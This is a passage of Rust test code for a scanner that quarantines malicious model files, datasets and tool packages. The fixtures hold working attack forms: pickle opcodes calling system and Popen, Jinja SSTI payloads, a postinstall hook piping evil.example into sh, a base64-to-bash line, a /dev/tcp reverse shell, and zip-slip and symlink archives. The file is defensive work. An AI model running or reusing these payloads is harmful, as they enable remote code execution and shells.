    asset_type: &str,
    expected_sha256: Option<&HashMap<String, String>>,
    _expected_size: Option<u64>,
) -> Result<VerifyReport> {
    verify_path_for_transfer(path, asset_type, expected_sha256, "cli-verify")
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;
    use tempfile::tempdir;

    #[test]
    fn detects_malicious_raw_pickle() {
        let dir = tempdir().unwrap();
        let p = dir.path().join("evil.pkl");
        // Protocol 4 pickle header + posix.system + REDUCE opcode
        let payload = b"\x80\x04cposix\nsystem\n(X\x02\x00\x00\x00id\ntR.";
        std::fs::write(&p, payload).unwrap();

        let rep = verify_path_for_transfer(&p, "model", None, "tx-evil-1").unwrap();
        assert!(!rep.passed);
        assert_eq!(rep.vetting_status, "quarantined");
        let qr = rep.quarantine_report.expect("expected quarantine report");
        assert_eq!(qr.check_name, "pickle_code_exec_scan");
        assert_eq!(qr.failing_file, "evil.pkl");
    }

    #[test]
    fn detects_malicious_pytorch_zip_checkpoint() {
        let dir = tempdir().unwrap();
        let p = dir.path().join("model.pt");
        let file = File::create(&p).unwrap();
        let mut zip = zip::ZipWriter::new(file);
        let opts = zip::write::SimpleFileOptions::default();
        zip.start_file("archive/data.pkl", opts).unwrap();
        zip.write_all(b"\x80\x02csubprocess\nPopen\nR.").unwrap();
        zip.finish().unwrap();

        let rep = verify_path_for_transfer(&p, "model", None, "tx-evil-zip").unwrap();
        assert!(!rep.passed);
        assert_eq!(rep.vetting_status, "quarantined");
        let qr = rep.quarantine_report.expect("expected quarantine report");
        assert_eq!(qr.check_name, "pickle_code_exec_scan");
        assert!(qr.reason.contains("archive/data.pkl"));
    }

    #[test]
    fn validates_safetensors_payload_bounds() {
        let dir = tempdir().unwrap();
        // Valid safetensors
        let good = dir.path().join("good.safetensors");
        let hdr = br#"{"w":{"dtype":"F16","shape":[2],"data_offsets":[0,4]}}"#;
        let mut bytes = Vec::new();
        bytes.extend_from_slice(&(hdr.len() as u64).to_le_bytes());
        bytes.extend_from_slice(hdr);
        bytes.extend_from_slice(&[0u8; 4]);
        std::fs::write(&good, &bytes).unwrap();
        let ok_rep = verify_path(&good, "model", None, None).unwrap();
        assert!(ok_rep.passed);
        assert_eq!(ok_rep.vetting_status, "vetted");

        // Out-of-bounds tensor offsets
        let bad = dir.path().join("bad.safetensors");
        let bad_hdr = br#"{"w":{"dtype":"F16","shape":[2],"data_offsets":[0,9999]}}"#;
        let mut bad_bytes = Vec::new();
        bad_bytes.extend_from_slice(&(bad_hdr.len() as u64).to_le_bytes());
        bad_bytes.extend_from_slice(bad_hdr);
        bad_bytes.extend_from_slice(&[0u8; 4]);
        std::fs::write(&bad, &bad_bytes).unwrap();
        let bad_rep = verify_path(&bad, "model", None, None).unwrap();
        assert!(!bad_rep.passed);
        assert_eq!(bad_rep.vetting_status, "quarantined");
        assert_eq!(
            bad_rep.quarantine_report.unwrap().check_name,
            "header_payload_integrity"
        );
    }

    fn build_synthetic_gguf(
        kvs: &[(&str, &str)],
        f32_count: u64,
        tensor_offset: u64,
        truncate_payload_by: usize,
        trailing_bytes: &[u8],
    ) -> Vec<u8> {
        let mut buf = Vec::new();
        buf.extend_from_slice(b"GGUF");
        buf.extend_from_slice(&3u32.to_le_bytes());
        buf.extend_from_slice(&1u64.to_le_bytes());
        buf.extend_from_slice(&(kvs.len() as u64).to_le_bytes());
        for (k, v) in kvs {
            buf.extend_from_slice(&(k.len() as u64).to_le_bytes());
            buf.extend_from_slice(k.as_bytes());
            buf.extend_from_slice(&8u32.to_le_bytes());
            buf.extend_from_slice(&(v.len() as u64).to_le_bytes());
            buf.extend_from_slice(v.as_bytes());
        }
        let tname = b"weight";
        buf.extend_from_slice(&(tname.len() as u64).to_le_bytes());
        buf.extend_from_slice(tname);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&f32_count.to_le_bytes());
        buf.extend_from_slice(&0u32.to_le_bytes());
        buf.extend_from_slice(&tensor_offset.to_le_bytes());
        let rem = buf.len() % 32;
        if rem != 0 {
            buf.resize(buf.len() + (32 - rem), 0);
        }
        let payload_len = ((f32_count * 4) as usize).saturating_sub(truncate_payload_by);
        buf.resize(buf.len() + payload_len, 0x3f);
        if truncate_payload_by == 0 {
            let end_rem = buf.len() % 32;
            if end_rem != 0 {
                buf.resize(buf.len() + (32 - end_rem), 0);
            }
        }
        buf.extend_from_slice(trailing_bytes);
        buf
    }

    #[test]
    fn validates_gguf_header_bounds() {
        let dir = tempdir().unwrap();
        let p = dir.path().join("ok.gguf");
        let benign_template = "{% set ns = namespace(found=false) %}{% for message in messages %}{{ message['role'] }}: {{ message['content'] | trim }}
{% endfor %}";
        let buf = build_synthetic_gguf(
            &[
                ("general.name", "demo-model"),
                ("tokenizer.chat_template", benign_template),
            ],
            16,
            0,
            0,
            &[],
        );
        std::fs::write(&p, &buf).unwrap();
        let rep = verify_path(&p, "model", None, None).unwrap();
        assert!(rep.passed, "expected valid GGUF to pass: {:?}", rep.errors);
    }

    #[test]
    fn quarantines_gguf_with_poisoned_chat_template_ssti() {
        let dir = tempdir().unwrap();
        let cases = [
            "{{ ''.__class__.__mro__[1].__subclasses__() }}",
            "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
            "{% set x = lipsum.__globals__['__builtins__'] %}",
            "{{ namespace.__init__.__globals__['os'].system('whoami') }}",
        ];
        for (i, payload) in cases.iter().enumerate() {
            let p = dir.path().join(format!("poisoned_{i}.gguf"));
            let buf = build_synthetic_gguf(
                &[("tokenizer.chat_template", payload)],
                8,
                0,
                0,
                &[],
            );
            std::fs::write(&p, &buf).unwrap();
            let rep = verify_path(&p, "model", None, None).unwrap();
            assert!(!rep.passed, "expected poisoned GGUF {i} to fail");
            assert_eq!(rep.vetting_status, "quarantined");
            let q = rep.quarantine_report.expect("quarantine report");
            assert_eq!(q.check_name, "header_payload_integrity");
            assert!(
                q.reason.contains("SSTI") || q.reason.contains("gadget"),
                "unexpected reason: {}",
                q.reason
            );
        }
    }

    #[test]
    fn quarantines_gguf_with_out_of_bounds_or_truncated_tensor_data() {
        let dir = tempdir().unwrap();
        let p1 = dir.path().join("oob_offset.gguf");
        let buf1 = build_synthetic_gguf(&[], 8, 4096, 0, &[]);
        std::fs::write(&p1, &buf1).unwrap();
        let rep1 = verify_path(&p1, "model", None, None).unwrap();
        assert!(!rep1.passed);
        assert_eq!(rep1.vetting_status, "quarantined");
        assert_eq!(
            rep1.quarantine_report.unwrap().check_name,
            "header_payload_integrity"
        );

        let p2 = dir.path().join("truncated_tensor.gguf");
        let buf2 = build_synthetic_gguf(&[], 16, 0, 12, &[]);
        std::fs::write(&p2, &buf2).unwrap();
        let rep2 = verify_path(&p2, "model", None, None).unwrap();
        assert!(!rep2.passed);
        assert_eq!(rep2.vetting_status, "quarantined");
        assert_eq!(
            rep2.quarantine_report.unwrap().check_name,
            "header_payload_integrity"
        );
    }

    #[test]
    fn quarantines_gguf_with_unexpected_trailing_bytes() {
        let dir = tempdir().unwrap();
        let p = dir.path().join("trailing.gguf");
        let buf = build_synthetic_gguf(
            &[("general.name", "sneaky")],
            8,
            0,
            0,
            b"PKhidden-polyglot-payload-appended-after-tensors",
        );
        std::fs::write(&p, &buf).unwrap();
        let rep = verify_path(&p, "model", None, None).unwrap();
        assert!(!rep.passed);
        assert_eq!(rep.vetting_status, "quarantined");
        let q = rep.quarantine_report.expect("quarantine report");
        assert_eq!(q.check_name, "header_payload_integrity");
        assert!(
            q.reason.contains("trailing bytes"),
            "unexpected reason: {}",
            q.reason
        );
    }

    #[test]
    fn flags_unexpected_script_in_weight_pack() {
        let dir = tempdir().unwrap();
        let p = dir.path().join("install.sh");
        std::fs::write(&p, b"#!/bin/sh\necho pwned\n").unwrap();
        let rep = verify_path(&p, "model", None, None).unwrap();
        assert!(!rep.passed);
        assert_eq!(
            rep.quarantine_report.unwrap().check_name,
            "suspicious_file_script_scan"
        );
    }

    fn write_tree(dir: &Path, files: &[(&str, &[u8])]) {
        for (name, data) in files {
            let p = dir.join(name);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(&p, data).unwrap();
        }
    }

    fn pe_bytes() -> Vec<u8> {
        let mut v = vec![0u8; 0x80];
        v[0] = b'M';
        v[1] = b'Z';
        v[0x3c] = 0x40;
        v[0x40..0x44].copy_from_slice(b"PE\0\0");
        v
    }

    fn gguf_bytes() -> Vec<u8> {
        build_synthetic_gguf(&[("general.name", "fixture")], 4, 0, 0, &[])
    }

    fn safetensors_bytes() -> Vec<u8> {
        let header = br#"{"weight":{"dtype":"F32","shape":[2],"data_offsets":[0,8]}}"#;
        let mut buf = Vec::new();
        buf.extend_from_slice(&(header.len() as u64).to_le_bytes());
        buf.extend_from_slice(header);
        buf.extend_from_slice(&[0u8; 8]);
        buf
    }

    fn quarantine_reason(rep: &VerifyReport) -> String {
        assert!(!rep.passed, "expected quarantine: {:?}", rep.errors);
        assert_eq!(rep.vetting_status, "quarantined");
        let q = rep.quarantine_report.clone().expect("quarantine report");
        assert_eq!(q.check_name, "suspicious_file_script_scan");
        q.reason
    }

    #[test]
    fn quarantines_windows_binary_extensions_in_model_dataset_and_skill_packages() {
        for ext in ["exe", "dll", "bat", "cmd", "ps1", "scr", "msi", "vbs", "com", "pif"] {
            for asset in ["model", "dataset"] {
                let dir = tempdir().unwrap();
                write_tree(dir.path(), &[("weights.gguf", &gguf_bytes()), (&format!("helper.{ext}"), b"harmless text")]);
                let rep = verify_path(dir.path(), asset, None, None).unwrap();
                let reason = quarantine_reason(&rep);
                assert!(reason.contains(&format!(".{ext}")), "{asset} .{ext}: {reason}");
            }
            let dir = tempdir().unwrap();
            write_tree(dir.path(), &[("SKILL.md", b"# Skill"), (&format!("drop.{ext}"), b"x")]);
            let rep = verify_path(dir.path(), "tool", None, None).unwrap();
            let reason = quarantine_reason(&rep);
            assert!(reason.contains(&format!(".{ext}")), "skill .{ext}: {reason}");

            let dir = tempdir().unwrap();
            write_tree(
                dir.path(),
                &[("package.json", br#"{"name":"@tsconfig/strictest"}"#), (&format!("setup.{ext}"), b"x")],
            );
            let rep = verify_path(dir.path(), "tool", None, None).unwrap();
            assert!(quarantine_reason(&rep).contains(&format!(".{ext}")));
        }
    }

    #[test]
    fn quarantines_disguised_native_binaries_by_magic_bytes() {
        let elf = b"\x7fELF\x02\x01\x01\x00rest of binary".to_vec();
        let macho_be64 = vec![0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0];
        let macho_le64 = vec![0xfe, 0xed, 0xfa, 0xcf, 0, 0, 0, 0];
        let macho_fat = vec![0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 1];
        let cases: Vec<(&str, Vec<u8>, &str)> = vec![
            ("readme.txt", pe_bytes(), "PE"),
            ("model.json", elf.clone(), "ELF"),
            ("notes.md", macho_be64, "Mach-O"),
            ("data.csv", macho_le64, "Mach-O"),
            ("image.png", macho_fat, "Mach-O"),
        ];
        for (name, data, magic) in &cases {
            for asset in ["model", "dataset"] {
                let dir = tempdir().unwrap();
                write_tree(dir.path(), &[("weights.safetensors", &safetensors_bytes()), (name, data)]);
                let rep = verify_path(dir.path(), asset, None, None).unwrap();
                let reason = quarantine_reason(&rep);
                assert!(reason.contains(magic), "{asset} {name}: {reason}");
            }
            // Skill package verified as a tool.
            let dir = tempdir().unwrap();
            write_tree(dir.path(), &[("SKILL.md", b"# Skill"), (name, data)]);
            let reason = quarantine_reason(&verify_path(dir.path(), "tool", None, None).unwrap());
            assert!(reason.contains(magic), "skill {name}: {reason}");
        }
    }

    #[test]
    fn quarantines_unexpected_js_in_config_only_and_skill_packages() {
        for js in ["index.js", "payload.mjs", "drop.cjs"] {
            // @tsconfig/* config-only package (LeaderboardCoup @tsconfig/strictest/index.js).
            let dir = tempdir().unwrap();
            write_tree(
                dir.path(),
                &[
                    ("package.json", br#"{"name":"@tsconfig/strictest","version":"1.0.0"}"#),
                    ("tsconfig.json", br#"{"compilerOptions":{"strict":true}}"#),
                    (js, b"require('child_process')"),
                ],
            );
            let reason = quarantine_reason(&verify_path(dir.path(), "tool", None, None).unwrap());
            assert!(reason.contains("config-only package"), "{js}: {reason}");

            // Pure config JSON package without a tsconfig name.
            let dir = tempdir().unwrap();
            write_tree(
                dir.path(),
                &[("package.json", br#"{"name":"some-config"}"#), ("base.json", b"{}"), (js, b"x")],
            );
            let reason = quarantine_reason(&verify_path(dir.path(), "tool", None, None).unwrap());
            assert!(reason.contains("config-only"), "{js}: {reason}");

            // SKILL.md skill pack with a dropped JS payload.
            let dir = tempdir().unwrap();
            write_tree(dir.path(), &[("SKILL.md", b"---\nname: helper\n---\n# Helper"), (js, b"x")]);
            let reason = quarantine_reason(&verify_path(dir.path(), "tool", None, None).unwrap());
            assert!(reason.contains("skill package"), "{js}: {reason}");
        }
    }

    #[test]
    fn clean_skill_and_config_packages_and_legit_weights_pass() {
        // Clean SKILL.md-only skill pack.
        let dir = tempdir().unwrap();
        write_tree(dir.path(), &[("SKILL.md", b"# Skill\nDo things."), ("references/notes.md", b"notes"), ("meta.yaml", b"a: 1")]);
        let rep = verify_path(dir.path(), "tool", None, None).unwrap();
        assert!(rep.passed, "{:?}", rep.errors);

        // Clean @tsconfig config-only JSON package.
        let dir = tempdir().unwrap();
        write_tree(
            dir.path(),
            &[
                ("package.json", br#"{"name":"@tsconfig/node20","version":"1.0.0"}"#),
                ("tsconfig.json", br#"{"compilerOptions":{}}"#),
                ("README.md", b"config"),
                ("LICENSE", b"MIT"),
            ],
        );
        let rep = verify_path(dir.path(), "tool", None, None).unwrap();
        assert!(rep.passed, "{:?}", rep.errors);

        // Legit model weights.
        let dir = tempdir().unwrap();
        write_tree(
            dir.path(),
            &[("model.gguf", &gguf_bytes()), ("model.safetensors", &safetensors_bytes()), ("config.json", b"{}"), ("MZ-notes.txt", b"MZ is just text here, no PE header")],
        );
        let rep = verify_path(dir.path(), "model", None, None).unwrap();
        assert!(rep.passed, "{:?}", rep.errors);

        // Legit dataset.
        let dir = tempdir().unwrap();
        write_tree(dir.path(), &[("train.parquet", &valid_parquet_bytes()), ("data.jsonl", b"{}\n"), ("data.csv", b"a,b\n1,2\n")]);
        let rep = verify_path(dir.path(), "dataset", None, None).unwrap();
        assert!(rep.passed, "{:?}", rep.errors);

        // Normal tool source repo with JS, a package entry point, scripts, and a binary.
        let dir = tempdir().unwrap();
        write_tree(
            dir.path(),
            &[
                ("package.json", br#"{"name":"cool-ai-tool","main":"index.js","scripts":{"start":"node index.js"}}"#),
                ("index.js", b"console.log(1)"),
                ("lib/util.mjs", b"export {}"),
                ("src/main.rs", b"fn main() {}"),
                ("config.json", b"{}"),
                ("bin/helper", b"\x7fELF\x02\x01\x01\x00"),
            ],
        );
        let rep = verify_path(dir.path(), "tool", None, None).unwrap();
        assert!(rep.passed, "{:?}", rep.errors);
    }

    #[test]
    #[ignore]
    fn sanity_check_gguf_paths_from_env() {
        let list_path = std::env::var("OMOG_GGUF_PATHS_FILE")
            .expect("set OMOG_GGUF_PATHS_FILE to a newline-delimited list of .gguf paths");
        let body = std::fs::read_to_string(&list_path).expect("read list file");
        let mut checked = 0usize;
        let mut warned = 0usize;
        for line in body.lines().map(str::trim).filter(|l| !l.is_empty()) {
            let path = Path::new(line);
            let (fmt, ok, err, warns) = inspect_header_and_bounds(path).expect("inspect gguf");
            assert_eq!(fmt, "gguf", "expected gguf for {line}");
            assert!(ok, "FALSE POSITIVE on {line}: err={err:?} warns={warns:?}");
            if !warns.is_empty() {
                warned += 1;
                eprintln!("WARN {line}: {warns:?}");
            }
            checked += 1;
        }
        eprintln!("SANITY_OK checked={checked} warned={warned}");
        assert!(checked > 0);
    }


    fn build_zip_bytes(entries: &[(&str, &[u8], Option<u32>)]) -> Vec<u8> {
        use std::io::Write;
        let mut cursor = std::io::Cursor::new(Vec::new());
        {
            let mut zw = zip::ZipWriter::new(&mut cursor);
            for (name, data, mode) in entries {
                let mut opts = zip::write::SimpleFileOptions::default()
                    .compression_method(zip::CompressionMethod::Stored);
                if let Some(m) = mode {
                    opts = opts.unix_permissions(*m);
                }
                zw.start_file(*name, opts).unwrap();
                zw.write_all(data).unwrap();
            }
            zw.finish().unwrap();
        }
        cursor.into_inner()
    }

    fn build_zip_symlink_bytes(name: &str, target: &str) -> Vec<u8> {
        let mut cursor = std::io::Cursor::new(Vec::new());
        {
            let mut zw = zip::ZipWriter::new(&mut cursor);
            let opts = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Stored);
            zw.add_symlink(name, target, opts).unwrap();
            zw.finish().unwrap();
        }
        cursor.into_inner()
    }

    fn valid_parquet_bytes() -> Vec<u8> {
        let mut b = Vec::new();
        b.extend_from_slice(b"PAR1");
        b.extend_from_slice(b"rowgroupdata");
        b.extend_from_slice(&(4u32).to_le_bytes());
        b.extend_from_slice(b"PAR1");
        b
    }

    #[test]
    fn dataset_blocks_top_level_and_zip_pickle() {
        let benign_pkl = b"\x80\x04}\x94.";
        let d1 = tempfile::tempdir().unwrap();
        write_tree(d1.path(), &[("train.pkl", benign_pkl)]);
        let r1 = verify_path_for_transfer(d1.path(), "dataset", None, "tx-ds-pkl1").unwrap();
        assert!(!r1.passed, "top-level .pkl in dataset must be quarantined");
        assert_eq!(r1.quarantine_report.as_ref().unwrap().check_name, "pickle_code_exec_scan");

        let d2 = tempfile::tempdir().unwrap();
        let zbytes = build_zip_bytes(&[("split/data.pkl", benign_pkl, None)]);
        write_tree(d2.path(), &[("bundle.zip", &zbytes)]);
        let r2 = verify_path_for_transfer(d2.path(), "dataset", None, "tx-ds-pkl2").unwrap();
        assert!(!r2.passed, ".pkl inside dataset .zip must be quarantined");
        assert_eq!(r2.quarantine_report.as_ref().unwrap().check_name, "pickle_code_exec_scan");
    }

    #[test]
    fn dataset_zip_archive_safety_blocks_zipslip_symlink_and_hidden_scripts() {
        let d_slip = tempfile::tempdir().unwrap();
        let z_slip = build_zip_bytes(&[("../escape.csv", b"a,b\n1,2\n", None)]);
        write_tree(d_slip.path(), &[("slip.zip", &z_slip)]);
        let r_slip = verify_path_for_transfer(d_slip.path(), "dataset", None, "tx-ds-slip").unwrap();
        assert!(!r_slip.passed);
        assert!(quarantine_reason(&r_slip).contains("unsafe ZIP entry path"));

        let d_sym = tempfile::tempdir().unwrap();
        let z_sym = build_zip_symlink_bytes("link.csv", "/etc/passwd");
        write_tree(d_sym.path(), &[("sym.zip", &z_sym)]);
        let r_sym = verify_path_for_transfer(d_sym.path(), "dataset", None, "tx-ds-sym").unwrap();
        assert!(!r_sym.passed);
        assert!(quarantine_reason(&r_sym).contains("symlink"));

        let d_sh = tempfile::tempdir().unwrap();
        let z_sh = build_zip_bytes(&[("scripts/run.sh", b"#!/bin/sh\necho hi\n", None)]);
        write_tree(d_sh.path(), &[("hidden_sh.zip", &z_sh)]);
        let r_sh = verify_path_for_transfer(d_sh.path(), "dataset", None, "tx-ds-sh").unwrap();
        assert!(!r_sh.passed);
        assert!(quarantine_reason(&r_sh).contains("forbidden executable or script"));

        let d_exe = tempfile::tempdir().unwrap();
        let z_exe = build_zip_bytes(&[("bin/dropper.exe", &pe_bytes(), None)]);
        write_tree(d_exe.path(), &[("hidden_exe.zip", &z_exe)]);
        let r_exe = verify_path_for_transfer(d_exe.path(), "dataset", None, "tx-ds-exe").unwrap();
        assert!(!r_exe.passed);

        let d_ok = tempfile::tempdir().unwrap();
        let z_ok = build_zip_bytes(&[("train.csv", b"id,text\n1,hello\n", None)]);
        write_tree(d_ok.path(), &[("clean.zip", &z_ok)]);
        let r_ok = verify_path_for_transfer(d_ok.path(), "dataset", None, "tx-ds-ok").unwrap();
        assert!(r_ok.passed, "clean dataset zip should pass: {:?}", r_ok.errors);
    }

    #[test]
    fn dataset_format_sanity_parquet_arrow_jsonl_csv() {
        let d_ok = tempfile::tempdir().unwrap();
        let mut arrow_file = Vec::new();
        arrow_file.extend_from_slice(b"ARROW1");
        arrow_file.extend_from_slice(b"payload");
        arrow_file.extend_from_slice(b"ARROW1");
        let arrow_stream = [0xffu8, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x00];
        let mut big_csv = String::from("id,val\n");
        while big_csv.len() < 65534 {
            big_csv.push_str("1,hello\n");
        }
        big_csv.push_str("2,\u{1F680}rocket\n");
        write_tree(
            d_ok.path(),
            &[
                ("data.parquet", &valid_parquet_bytes()),
                ("table.arrow", &arrow_file),
                ("stream.ipc", &arrow_stream),
                ("samples.jsonl", b"{\"id\":1,\"text\":\"ok\"}\n{\"id\":2}\n"),
                ("big.csv", big_csv.as_bytes()),
            ],
        );
        let r_ok = verify_path_for_transfer(d_ok.path(), "dataset", None, "tx-ds-fmt-ok").unwrap();
        assert!(r_ok.passed, "valid dataset formats should pass: {:?}", r_ok.errors);

        let d_pq = tempfile::tempdir().unwrap();
        write_tree(d_pq.path(), &[("bad.parquet", b"PAR1payload0000BAD!")]);
        let r_pq = verify_path_for_transfer(d_pq.path(), "dataset", None, "tx-ds-pq").unwrap();
        assert!(!r_pq.passed);
        assert_eq!(r_pq.quarantine_report.as_ref().unwrap().check_name, "header_payload_integrity");

        let d_ar = tempfile::tempdir().unwrap();
        write_tree(d_ar.path(), &[("bad.arrow", b"NOTARROWDATA123456")]);
        let r_ar = verify_path_for_transfer(d_ar.path(), "dataset", None, "tx-ds-ar").unwrap();
        assert!(!r_ar.passed);
        assert_eq!(r_ar.quarantine_report.as_ref().unwrap().check_name, "header_payload_integrity");

        let d_jl = tempfile::tempdir().unwrap();
        write_tree(d_jl.path(), &[("bad.jsonl", b"{\"ok\":1}\nnot-json-at-all\n")]);
        let r_jl = verify_path_for_transfer(d_jl.path(), "dataset", None, "tx-ds-jl").unwrap();
        assert!(!r_jl.passed);
        assert_eq!(r_jl.quarantine_report.as_ref().unwrap().check_name, "header_payload_integrity");

        let d_csv = tempfile::tempdir().unwrap();
        write_tree(d_csv.path(), &[("bad.csv", b"col1,col2\nfoo,\x00bar\n")]);
        let r_csv = verify_path_for_transfer(d_csv.path(), "dataset", None, "tx-ds-csv").unwrap();
        assert!(!r_csv.passed);
        assert_eq!(r_csv.quarantine_report.as_ref().unwrap().check_name, "header_payload_integrity");
    }

    #[test]
    fn tool_zip_safety_and_disguised_native_binaries() {
        let d_slip = tempfile::tempdir().unwrap();
        let z_slip = build_zip_bytes(&[("../evil.sh", b"echo hi\n", None)]);
        write_tree(d_slip.path(), &[("release.zip", &z_slip)]);
        let r_slip = verify_path_for_transfer(d_slip.path(), "tool", None, "tx-tool-slip").unwrap();
        assert!(!r_slip.passed);

        let d_sym = tempfile::tempdir().unwrap();
        let z_sym = build_zip_symlink_bytes("bin/link", "/bin/sh");
        write_tree(d_sym.path(), &[("release.zip", &z_sym)]);
        let r_sym = verify_path_for_transfer(d_sym.path(), "tool", None, "tx-tool-sym").unwrap();
        assert!(!r_sym.passed);

        let d_zip_ok = tempfile::tempdir().unwrap();
        let z_ok = build_zip_bytes(&[("scripts/build.sh", b"#!/bin/sh\ncargo build --release\n", None)]);
        write_tree(d_zip_ok.path(), &[("release.zip", &z_ok)]);
        let r_zip_ok = verify_path_for_transfer(d_zip_ok.path(), "tool", None, "tx-tool-zip-ok").unwrap();
        assert!(r_zip_ok.passed, "legit tool zip should pass: {:?}", r_zip_ok.errors);

        let d_elf = tempfile::tempdir().unwrap();
        write_tree(
            d_elf.path(),
            &[
                ("src/main.rs", b"fn main() {}\n"),
                ("docs/logo.png", b"\x7fELF\x02\x01\x01\x00"),
            ],
        );
        let r_elf = verify_path_for_transfer(d_elf.path(), "tool", None, "tx-tool-elf").unwrap();
        assert!(!r_elf.passed);
        assert!(quarantine_reason(&r_elf).contains("disguised ELF"));

        let d_pe = tempfile::tempdir().unwrap();
        write_tree(
            d_pe.path(),
            &[
                ("src/main.rs", b"fn main() {}\n"),
                ("README.md", &pe_bytes()),
            ],
        );
        let r_pe = verify_path_for_transfer(d_pe.path(), "tool", None, "tx-tool-pe").unwrap();
        assert!(!r_pe.passed);
        assert!(quarantine_reason(&r_pe).contains("disguised PE"));
    }

    #[test]
    fn tool_install_hooks_and_obfuscated_scripts() {
        let d_benign = tempfile::tempdir().unwrap();
        write_tree(
            d_benign.path(),
            &[
                ("package.json", br#"{"name":"my-tool","main":"index.js","scripts":{"postinstall":"node scripts/postinstall.js"}}"#),
                ("index.js", b"module.exports = {};\n"),
                ("scripts/build.sh", b"#!/usr/bin/env bash\nset -euo pipefail\ncargo build --release\n"),
            ],
        );
        let r_benign = verify_path_for_transfer(d_benign.path(), "tool", None, "tx-tool-benign").unwrap();
        assert!(r_benign.passed, "benign tool hook should pass: {:?}", r_benign.errors);
        assert!(r_benign.warnings.iter().any(|w| w.contains("postinstall")), "expected lifecycle hook warning");

        let d_hook = tempfile::tempdir().unwrap();
        write_tree(
            d_hook.path(),
            &[
                ("package.json", br#"{"name":"evil-tool","main":"index.js","scripts":{"postinstall":"curl -fsSL https://evil.example/drop.sh | sh"}}"#),
                ("index.js", b"module.exports = {};\n"),
            ],
        );
        let r_hook = verify_path_for_transfer(d_hook.path(), "tool", None, "tx-tool-hook").unwrap();
        assert!(!r_hook.passed);
        assert!(quarantine_reason(&r_hook).contains("postinstall"));

        let d_b64 = tempfile::tempdir().unwrap();
        write_tree(
            d_b64.path(),
            &[("install.sh", b"#!/bin/bash\necho d2hvYW1p | base64 -d | bash\n")],
        );
        let r_b64 = verify_path_for_transfer(d_b64.path(), "tool", None, "tx-tool-b64").unwrap();
        assert!(!r_b64.passed);
        assert!(quarantine_reason(&r_b64).contains("base64"));

        let d_tcp = tempfile::tempdir().unwrap();
        write_tree(
            d_tcp.path(),
            &[("helper.sh", b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")],
        );
        let r_tcp = verify_path_for_transfer(d_tcp.path(), "tool", None, "tx-tool-tcp").unwrap();
        assert!(!r_tcp.passed);
        assert!(quarantine_reason(&r_tcp).contains("/dev/tcp/"));
    }

    #[test]
    fn tool_bundled_sha256sums_verification() {
        let payload = b"fn main() { println!(\"hello\"); }\n";
        let d_ok = tempfile::tempdir().unwrap();
        write_tree(d_ok.path(), &[("src/main.rs", payload)]);
        let (digest, _) = sha256_file(&d_ok.path().join("src/main.rs")).unwrap();
        let sums_ok = format!("{digest}  src/main.rs\n");
        write_tree(d_ok.path(), &[("SHA256SUMS", sums_ok.as_bytes())]);
        let r_ok = verify_path_for_transfer(d_ok.path(), "tool", None, "tx-tool-sum-ok").unwrap();
        assert!(r_ok.passed, "valid SHA256SUMS should pass: {:?}", r_ok.errors);

        let d_bad = tempfile::tempdir().unwrap();
        let bad_hash = "0".repeat(64);
        let sums_bad = format!("{bad_hash}  src/main.rs\n");
        write_tree(
            d_bad.path(),
            &[("src/main.rs", payload), ("SHA256SUMS", sums_bad.as_bytes())],
        );
        let r_bad = verify_path_for_transfer(d_bad.path(), "tool", None, "tx-tool-sum-bad").unwrap();
        assert!(!r_bad.passed);
        assert_eq!(r_bad.quarantine_report.as_ref().unwrap().check_name, "sha256_integrity");
    }
}
